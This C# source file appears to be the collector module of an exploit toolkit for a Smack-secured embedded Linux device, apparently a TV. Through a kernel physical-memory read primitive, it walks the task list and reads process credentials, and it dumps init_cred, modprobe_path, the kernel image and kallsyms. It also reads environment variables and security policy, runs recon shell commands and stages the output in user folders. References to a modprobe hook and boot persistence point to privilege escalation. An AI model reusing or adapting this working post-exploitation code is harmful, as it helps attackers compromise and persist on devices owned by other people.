using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Security.Cryptography;
using System.Text;
using System.Threading.Tasks;

namespace VetroPhysmapProbe
{
    internal static class Collector
    {
        private static readonly string[] Tags = { "doc", "dl", "med", "media", "tmp", "shm" };
        private static string[] GetDirs()
        {
            return new string[] {
                "/opt/usr/home/owner/content/Documents",
                "/opt/usr/home/owner/content/Downloads",
                "/opt/usr/media/vprobe",
                "/opt/usr/media",
                "/tmp",
                Payload.WorkDir
            };
        }

        private static string ErrTag(Exception e)
        {
            if (e is UnauthorizedAccessException) return "EACCES";
            if (e is DirectoryNotFoundException) return "ENOENT";
            if (e is FileNotFoundException) return "ENOENT";
            if (e is IOException) return "EIO";
            return e.GetType().Name;
        }

        private static byte[] ReadCap(string path, int maxBytes)
        {
            using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
            {
                var ms = new MemoryStream();
                byte[] buf = new byte[65536];
                while (ms.Length < maxBytes)
                {
                    int want = (int)Math.Min(buf.Length, maxBytes - ms.Length);
                    int n = fs.Read(buf, 0, want);
                    if (n <= 0) break;
                    ms.Write(buf, 0, n);
                }
                return ms.ToArray();
            }
        }

        private static void AppendFile(StringBuilder sb, string path, int maxBytes)
        {
            sb.AppendLine("--- FILE " + path);
            try
            {
                if (Directory.Exists(path)) { sb.AppendLine("ISDIR"); return; }
                if (!File.Exists(path))
                {
                    int fd = Native.open(path, 0);
                    if (fd >= 0) Native.close(fd);
                    else { int en = Native.Errno(); sb.AppendLine("NOFILE errno=" + en); return; }
                }
                byte[] b = ReadCap(path, maxBytes);
                string t = Encoding.UTF8.GetString(b).Replace('\0', ' ');
                sb.Append(t);
                if (t.Length > 0 && t[t.Length - 1] != '\n') sb.AppendLine();
                if (b.Length >= maxBytes) sb.AppendLine("[read cap " + maxBytes + " bytes]");
            }
            catch (Exception e) { sb.AppendLine("ERR " + ErrTag(e) + ": " + e.Message); }
        }

        private static void AppendDir(StringBuilder sb, string path)
        {
            sb.AppendLine("--- DIR " + path);
            try
            {
                if (!Directory.Exists(path))
                {
                    int fd = Native.open(path, 0);
                    if (fd >= 0) { Native.close(fd); sb.AppendLine("NOENT?"); }
                    else { int en = Native.Errno(); sb.AppendLine("NOENT errno=" + en); }
                    return;
                }
                string[] ents = Directory.GetFileSystemEntries(path);
                foreach (string e in ents)
                {
                    try
                    {
                        string name = Path.GetFileName(e);
                        if (Directory.Exists(e)) sb.AppendLine("d " + name);
                        else { var fi = new FileInfo(e); sb.AppendLine("f " + name + " " + fi.Length); }
                    }
                    catch (Exception ee) { sb.AppendLine("? " + Path.GetFileName(e) + " " + ErrTag(ee)); }
                }
            }
            catch (Exception e) { sb.AppendLine("ERR " + ErrTag(e) + ": " + e.Message); }
        }

        private static void AppendHex(StringBuilder sb, string label, byte[] b, int len)
        {
            if (len > b.Length) len = b.Length;
            sb.AppendLine("--- HEX " + label + " len=0x" + len.ToString("x"));
            for (int i = 0; i < len; i += 16)
            {
                int n = Math.Min(16, len - i);
                sb.Append(i.ToString("x4")).Append(": ");
                for (int j = 0; j < n; j++) sb.Append(b[i + j].ToString("x2"));
                sb.AppendLine();
            }
        }

        // The bundle reuses this for its probe files, so it stays the one shell runner in the package.
        internal static string RunSh(string cmd, int timeoutMs)
        {
            var sb = new StringBuilder();
            sb.AppendLine("--- SHELL: " + cmd);
            try
            {
                var psi = new ProcessStartInfo();
                psi.FileName = "/bin/sh";
                psi.ArgumentList.Add("-c");
                psi.ArgumentList.Add(cmd);
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                psi.RedirectStandardInput = true;
                psi.RedirectStandardOutput = true;
                psi.RedirectStandardError = true;
                psi.EnvironmentVariables["PATH"] = "/usr/bin:/bin:/usr/sbin:/sbin";
                using (var p = Process.Start(psi))
                {
                    if (p == null) { sb.AppendLine("start null"); return sb.ToString(); }
                    try { p.StandardInput.Close(); } catch { }
                    Task<string> ot = p.StandardOutput.ReadToEndAsync();
                    Task<string> et = p.StandardError.ReadToEndAsync();
                    bool exited = p.WaitForExit(timeoutMs);
                    if (!exited) { try { p.Kill(); } catch { } }
                    string o = "", e = "";
                    try { if (ot.Wait(3000)) o = ot.Result; } catch { }
                    try { if (et.Wait(3000)) e = et.Result; } catch { }
                    if (o.Length > 48000) o = o.Substring(0, 48000) + "\n[truncated]";
                    if (e.Length > 8000) e = e.Substring(0, 8000) + "\n[truncated]";
                    if (o.Length > 0) sb.AppendLine(o);
                    if (e.Length > 0) { sb.AppendLine("--- stderr:"); sb.AppendLine(e); }
                    if (!exited) sb.AppendLine("[timeout]");
                }
            }
            catch (Exception ex) { sb.AppendLine("RunSh ERR " + ErrTag(ex) + ": " + ex.Message); }
            return sb.ToString();
        }

        private static void AppendTasks(PhysMem mem, uint delta, K.Variant variant, StringBuilder sb, out byte[] tasksBin)
        {
            var ms = new MemoryStream();
            uint headNode = variant.InitTask + variant.TasksOff;
            uint node = headNode;
            int count = 0;
            sb.AppendLine("=== KERNEL TASKS init_task=0x" + variant.InitTask.ToString("x8") + " head=0x" + headNode.ToString("x8") + " ===");
            try
            {
                while (count < 1024)
                {
                    uint taskVirt = node - variant.TasksOff;
                    if (!K.IsLowmem(taskVirt) || (node & 3u) != 0) { sb.AppendLine("TASK_STOP bad node=0x" + node.ToString("x8")); break; }
                    uint tPhys = K.Phys(taskVirt, delta);
                    byte[] raw = mem.ReadBytes(tPhys, 0x400);
                    ms.Write(raw, 0, raw.Length);
                    int ci = (int)variant.CommOff;
                    int ce = ci;
                    while (ce < ci + 16 && ce < raw.Length && raw[ce] != 0) ce++;
                    string comm = Encoding.ASCII.GetString(raw, ci, ce - ci);
                    uint pid = BitConverter.ToUInt32(raw, (int)variant.PidOff);
                    uint tgid = BitConverter.ToUInt32(raw, (int)(variant.PidOff + 4));
                    uint credV = BitConverter.ToUInt32(raw, (int)variant.CredOff);
                    uint rcredV = BitConverter.ToUInt32(raw, (int)variant.RealCredOff);
                    string credStr = " cred=0x" + credV.ToString("x8") + " rcred=0x" + rcredV.ToString("x8");
                    if (K.IsLowmem(credV))
                    {
                        try
                        {
                            uint cp = K.Phys(credV, delta);
                            byte[] cb = mem.ReadBytes(cp, 0x60);
                            uint uid = BitConverter.ToUInt32(cb, 4), gid = BitConverter.ToUInt32(cb, 8);
                            uint suid = BitConverter.ToUInt32(cb, 0xc), sgid = BitConverter.ToUInt32(cb, 0x10);
                            uint euid = BitConverter.ToUInt32(cb, 0x14), egid = BitConverter.ToUInt32(cb, 0x18);
                            uint fsuid = BitConverter.ToUInt32(cb, 0x1c), fsgid = BitConverter.ToUInt32(cb, 0x20);
                            credStr += " uid=" + uid + " gid=" + gid + " suid=" + suid + " sgid=" + sgid
                                     + " euid=" + euid + " egid=" + egid + " fsuid=" + fsuid + " fsgid=" + fsgid
                                     + " caps=" + BitConverter.ToString(cb, 0x30, 0x20).Replace("-", "");
                        }
                        catch (Exception ce2) { credStr += " credERR=" + ErrTag(ce2); }
                    }
                    sb.AppendLine("TASK " + count + " nodeVA=0x" + node.ToString("x8") + " taskVA=0x" + taskVirt.ToString("x8")
                        + " phys=0x" + tPhys.ToString("x8") + " pid=" + pid + " tgid=" + tgid + " comm=" + comm + credStr);
                    count++;
                    uint np = K.Phys(node, delta);
                    uint nextNode = mem.Read32(np);
                    if (nextNode == headNode) { sb.AppendLine("TASK_END count=" + count); break; }
                    if (nextNode == node) { sb.AppendLine("TASK_LOOP self"); break; }
                    node = nextNode;
                }
            }
            catch (Exception e) { sb.AppendLine("TASKS_ERR " + ErrTag(e) + ": " + e.Message); }
            tasksBin = ms.ToArray();
        }

        private static void AppendKernel(PhysMem mem, uint delta, K.Variant variant, StringBuilder sb,
            out byte[] kernelBin, out byte[] tasksBin, out byte[] kallsymsBin, out byte[] configGz)
        {
            kernelBin = null; tasksBin = null; kallsymsBin = null; configGz = null;

            sb.AppendLine("=== SYSTEM ===");
            sb.AppendLine("now=" + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss")
                + " uid=" + Native.getuid() + " gid=" + Native.getgid()
                + " euid=" + Native.geteuid() + " egid=" + Native.getegid()
                + " pid=" + Native.getpid());
            try { sb.AppendLine("self_comm=" + File.ReadAllText("/proc/self/comm").Trim()); } catch { }
            try { sb.AppendLine("self_smack=" + File.ReadAllText("/proc/self/attr/current").Trim()); } catch { }

            string[] files = {
                "/proc/version", "/proc/cmdline", "/proc/cpuinfo", "/proc/meminfo", "/proc/modules",
                "/proc/filesystems", "/proc/devices", "/proc/misc", "/proc/partitions", "/proc/interrupts",
                "/proc/softirqs", "/proc/loadavg", "/proc/uptime", "/proc/self/status",
                "/proc/self/attr/current", "/proc/self/cgroup", "/proc/self/mountinfo", "/proc/mounts",
                "/proc/self/limits", "/proc/self/stat", "/proc/self/maps", "/proc/self/smaps",
                "/proc/self/environ", "/proc/1/status", "/proc/1/cmdline", "/proc/1/attr/current",
                "/proc/sys/kernel/modprobe", "/proc/sys/kernel/kptr_restrict", "/proc/sys/kernel/dmesg_restrict",
                "/proc/sys/kernel/randomize_va_space", "/proc/sys/kernel/perf_event_paranoid",
                "/proc/sys/kernel/unprivileged_bpf_disabled", "/proc/sys/kernel/modules_disabled",
                "/proc/sys/kernel/overflowuid", "/proc/sys/kernel/overflowgid", "/proc/sys/kernel/core_pattern",
                "/proc/sys/kernel/hostname", "/proc/sys/kernel/osrelease", "/proc/sys/kernel/ostype",
                "/proc/sys/kernel/version", "/proc/sys/kernel/printk", "/proc/sys/kernel/panic_on_oops",
                "/proc/sys/kernel/ns_last_pid", "/proc/sys/vm/mmap_min_addr", "/proc/sys/user/max_user_namespaces",
                "/proc/iomem", "/proc/ioports", "/proc/zoneinfo", "/proc/buddyinfo", "/proc/pagetypeinfo",
                "/proc/vmstat", "/proc/swaps", "/proc/net/dev", "/proc/net/tcp", "/proc/net/unix",
                "/etc/os-release", "/etc/prd_info.ini",
                "/etc/smack/accesses.d/default-ac-domains", "/etc/smack/accesses.d/home-smack",
                "/etc/smack/accesses.d/lib-softapprovider-tv",
                "/etc/rc.d/init.d/smack_apply", "/etc/rc.d/init.d/smack_apply_app",
                "/usr/share/security-manager/policy/app-rules-template.smack",
                "/usr/share/security-manager/policy/pkg-rules-template.smack",
                "/usr/share/security-manager/policy/author-rules-template.smack",
                "/opt/var/security-manager/rules-merged/rules.merged"
            };
            int[] caps = {
                4096, 2048, 16384, 8192, 16384,
                8192, 8192, 4096, 8192, 16384,
                8192, 1024, 1024, 8192,
                1024, 2048, 16384, 16384,
                4096, 1024, 16384, 32768,
                4096, 8192, 1024, 1024,
                512, 512, 512,
                512, 512,
                512, 512,
                512, 512, 512,
                512, 512, 512,
                512, 4096, 512,
                512, 512, 512,
                16384, 4096, 16384, 4096, 16384,
                8192, 4096, 4096, 4096, 8192,
                4096, 4096,
                8192, 8192,
                8192,
                8192, 8192,
                16384,
                16384,
                16384,
                262144
            };
            int nf = Math.Min(files.Length, caps.Length);
            for (int i = 0; i < nf; i++) AppendFile(sb, files[i], caps[i]);

            try { kallsymsBin = ReadCap("/proc/kallsyms", 8 * 1024 * 1024); sb.AppendLine("=== /proc/kallsyms bytes=" + kallsymsBin.Length + " ==="); }
            catch (Exception e) { sb.AppendLine("/proc/kallsyms ERR " + ErrTag(e) + ": " + e.Message); }
            try
            {
                if (File.Exists("/proc/config.gz")) { configGz = ReadCap("/proc/config.gz", 2 * 1024 * 1024); sb.AppendLine("=== /proc/config.gz bytes=" + configGz.Length + " ==="); }
            }
            catch (Exception e) { sb.AppendLine("/proc/config.gz ERR " + ErrTag(e)); }

            AppendDir(sb, "/sys/fs/smackfs");
            try
            {
                if (Directory.Exists("/sys/fs/smackfs"))
                {
                    foreach (string f in Directory.GetFiles("/sys/fs/smackfs"))
                        AppendFile(sb, f, 131072);
                }
            }
            catch (Exception e) { sb.AppendLine("smackfs ERR " + ErrTag(e)); }

            AppendDir(sb, "/sys/module/uep");
            try { AppendFile(sb, "/sys/module/uep/parameters/enabled", 1024); } catch { }
            AppendDir(sb, "/sys/module/uep/parameters");

            AppendDir(sb, "/dev");
            AppendDir(sb, "/dev/snd");
            AppendDir(sb, "/dev/shm");
            AppendDir(sb, Payload.WorkDir);
            AppendDir(sb, "/tmp");
            AppendDir(sb, "/opt/usr/home/owner/content");
            AppendDir(sb, "/opt/usr/home/owner/content/Documents");
            AppendDir(sb, "/opt/usr/home/owner/content/Downloads");
            AppendDir(sb, "/opt/usr/media");
            AppendDir(sb, "/opt/usr/media/vprobe");

            foreach (string f in new[] { "RESULT_fulla", "RESULT_fullb", "out.txt", "FAT_OK_fulla", "FAT_OK_fullb" })
                AppendFile(sb, Payload.WorkDir + "/" + f, 16384);
            AppendFile(sb, "/dev/shm/vetro-modprobe-ran.txt", 4096);
            AppendFile(sb, "/dev/shm/x", 4096);
            AppendFile(sb, "/opt/etc/persist-boot.txt", 4096);
            AppendFile(sb, "/opt/usr/media/vprobe/hook-debug.txt", 4096);
            AppendFile(sb, "/tmp/vetro-hook-debug.txt", 4096);
            AppendFile(sb, "/tmp/vetro-agent-launch.log", 1024);
            AppendFile(sb, "/dev/shm/vetro-agent-lock.log", 4096);

            sb.AppendLine("=== SHELL ===");
            sb.AppendLine(RunSh("id; echo ---; uname -a; echo ---; cat /proc/self/attr/current; echo ---; umask; echo ---; ls -la /dev/snd /dev/shm " + Payload.WorkDir + " /tmp 2>&1 | head -200", 5000));
            sb.AppendLine(RunSh("ps -ef 2>&1 | head -150", 5000));
            sb.AppendLine(RunSh("mount 2>&1 | head -80", 5000));
            sb.AppendLine(RunSh("dmesg 2>&1 | tail -120", 5000));
            sb.AppendLine(RunSh("ls -la /opt/usr/home/owner/content /opt/usr/home/owner/content/Documents /opt/usr/home/owner/content/Downloads /opt/usr/media /opt/usr/media/vprobe 2>&1 | head -160", 5000));

            try
            {
                int fd = Native.open("/dev/kmsg", 0 | 0x800);
                if (fd < 0) sb.AppendLine("/dev/kmsg open errno=" + Native.Errno());
                else
                {
                    byte[] kb = new byte[65536];
                    int total = 0;
                    for (int i = 0; i < 8 && total < kb.Length; i++)
                    {
                        int n = Native.read(fd, kb, kb.Length - total);
                        if (n <= 0) { if (total == 0) sb.AppendLine("/dev/kmsg read n=" + n + " errno=" + Native.Errno()); break; }
                        total += n;
                    }
                    Native.close(fd);
                    if (total > 0)
                    {
                        sb.AppendLine("=== /dev/kmsg bytes=" + total + " ===");
                        sb.AppendLine(Encoding.UTF8.GetString(kb, 0, total).Replace('\0', ' '));
                    }
                }
            }
            catch (Exception e) { sb.AppendLine("/dev/kmsg ERR " + ErrTag(e)); }

            sb.AppendLine("=== KERNEL STRUCTURES ===");
            try
            {
                uint itp = K.Phys(variant.InitTask, delta);
                AppendHex(sb, "init_task@0x" + variant.InitTask.ToString("x8") + " phys=0x" + itp.ToString("x8"), mem.ReadBytes(itp, 0x200), 0x200);
                uint icp = K.Phys(variant.InitCred, delta);
                AppendHex(sb, "init_cred@0x" + variant.InitCred.ToString("x8") + " phys=0x" + icp.ToString("x8"), mem.ReadBytes(icp, 0x100), 0x100);
                uint modVirt = K.ModprobeVA;
                uint modp = K.Phys(modVirt, delta);
                byte[] mb = mem.ReadBytes(modp, 256);
                string mt = Encoding.ASCII.GetString(mb);
                int mz = mt.IndexOf('\0'); if (mz >= 0) mt = mt.Substring(0, mz);
                sb.AppendLine("modprobe_path VA=0x" + modVirt.ToString("x8") + " phys=0x" + modp.ToString("x8") + " str=" + mt);
                AppendHex(sb, "modprobe_path", mb, 64);
                if (variant.Name == "PTMU-1722.1")
                {
                    try
                    {
                        uint mbp = K.Phys(0xC08BAF84u, delta);
                        AppendHex(sb, "memblock@0xC08BAF84 phys=0x" + mbp.ToString("x8"), mem.ReadBytes(mbp, 0x100), 0x100);
                    }
                    catch (Exception e) { sb.AppendLine("memblock ERR " + ErrTag(e)); }
                }
            }
            catch (Exception e) { sb.AppendLine("KERNEL STRUCT ERR " + ErrTag(e) + ": " + e.Message); }

            sb.AppendLine("=== SPARSEMEM FLAG ===");
            try { sb.AppendLine("flag VA=0x" + K.SPARSEMEM_FLAG_VA.ToString("x8") + " phys=0x" + K.Phys(K.SPARSEMEM_FLAG_VA, delta).ToString("x8") + " val=0x" + K.SparsememFlag.ToString("x8") + " mode=" + K.SparsememMode); } catch { }
            if (K.Va2Pa != null)
            {
                sb.AppendLine("=== SPARSEMEM VA2PA_TBL (" + K.Va2Pa.Length + ") ===");
                for (int i = 0; i < K.Va2Pa.Length; i++)
                    sb.AppendLine("VA2PA[" + i + "]=0x" + K.Va2Pa[i].ToString("x8"));
                try
                {
                    uint pa2vaPhys = K.Phys(K.SPARSEMEM_VA2PA_VA + 0x400u, delta);
                    sb.AppendLine("=== SPARSEMEM PA2VA_TBL phys=0x" + pa2vaPhys.ToString("x8") + " ===");
                    for (int i = 0; i < 192; i++)
                        sb.AppendLine("PA2VA[" + i + "]=0x" + mem.Read32(pa2vaPhys + (uint)(i * 4)).ToString("x8"));
                }
                catch (Exception e) { sb.AppendLine("PA2VA ERR " + ErrTag(e)); }
            }

            AppendTasks(mem, delta, variant, sb, out tasksBin);

            try
            {
                uint kstart = K.Phys(K.KIMG_VIRT, delta) & 0xFFFFF000u;
                kernelBin = mem.ReadBytes(kstart, 0x1000000);
                string ksha = "";
                using (var sha = SHA256.Create()) ksha = BitConverter.ToString(sha.ComputeHash(kernelBin)).Replace("-", "").ToLowerInvariant();
                sb.AppendLine("=== KERNEL IMAGE phys=0x" + kstart.ToString("x8") + " len=0x1000000 sha256=" + ksha + " ===");
                sb.AppendLine("first64=" + BitConverter.ToString(kernelBin, 0, 64).Replace("-", ""));
            }
            catch (Exception e) { sb.AppendLine("KERNEL_IMAGE ERR " + ErrTag(e) + ": " + e.Message); kernelBin = null; }
        }

        internal static string Run(PhysMem mem, uint delta, K.Variant variant, string report, string screen)
        {
            var sb = new StringBuilder();
            sb.AppendLine("=== VETRO COLLECT 2.9.43 ===");
            sb.AppendLine("=== REPORT LOG START ===");
            try { sb.AppendLine(report); } catch { }
            sb.AppendLine("=== REPORT LOG END ===");
            sb.AppendLine("=== SCREEN ===");
            try { sb.AppendLine(screen); } catch { }

            byte[] kernel = null, tasks = null, kallsyms = null, configgz = null;
            try { AppendKernel(mem, delta, variant, sb, out kernel, out tasks, out kallsyms, out configgz); }
            catch (Exception e) { sb.AppendLine("COLLECT INNER ERR " + ErrTag(e) + ": " + e.Message); }

            string text = sb.ToString();
            var st = new StringBuilder();
            int binCopies = 0;
            string[] dirs = GetDirs();
            for (int i = 0; i < dirs.Length; i++)
            {
                string tag = Tags[i], dir = dirs[i], status = "ok";
                bool created = false;
                try
                {
                    if (!Directory.Exists(dir))
                    {
                        if (tag == "med") { Directory.CreateDirectory(dir); created = true; }
                        else throw new DirectoryNotFoundException();
                    }
                    File.WriteAllText(Path.Combine(dir, "vetro-collect.txt"), text, new UTF8Encoding(false));
                    if (binCopies < 3)
                    {
                        try
                        {
                            if (kernel != null) File.WriteAllBytes(Path.Combine(dir, "vetro-kernel-16m.bin"), kernel);
                            if (tasks != null) File.WriteAllBytes(Path.Combine(dir, "vetro-tasks.bin"), tasks);
                            if (kallsyms != null) File.WriteAllBytes(Path.Combine(dir, "vetro-kallsyms.txt"), kallsyms);
                            if (configgz != null) File.WriteAllBytes(Path.Combine(dir, "vetro-config.gz"), configgz);
                            binCopies++;
                        }
                        catch (Exception be) { status = "txt-ok/bin-" + ErrTag(be); }
                    }
                    if (created && status == "ok") status = "ok*";
                }
                catch (Exception e) { status = ErrTag(e); }
                st.Append(tag).Append('=').Append(status).Append(' ');
            }
            string summary = st.ToString().Trim()
                + " K=" + (kernel != null ? "16M" : "-")
                + " T=" + (tasks != null ? tasks.Length.ToString() : "-")
                + " KS=" + (kallsyms != null ? kallsyms.Length.ToString() : "-");
            return summary;
        }
    }
}
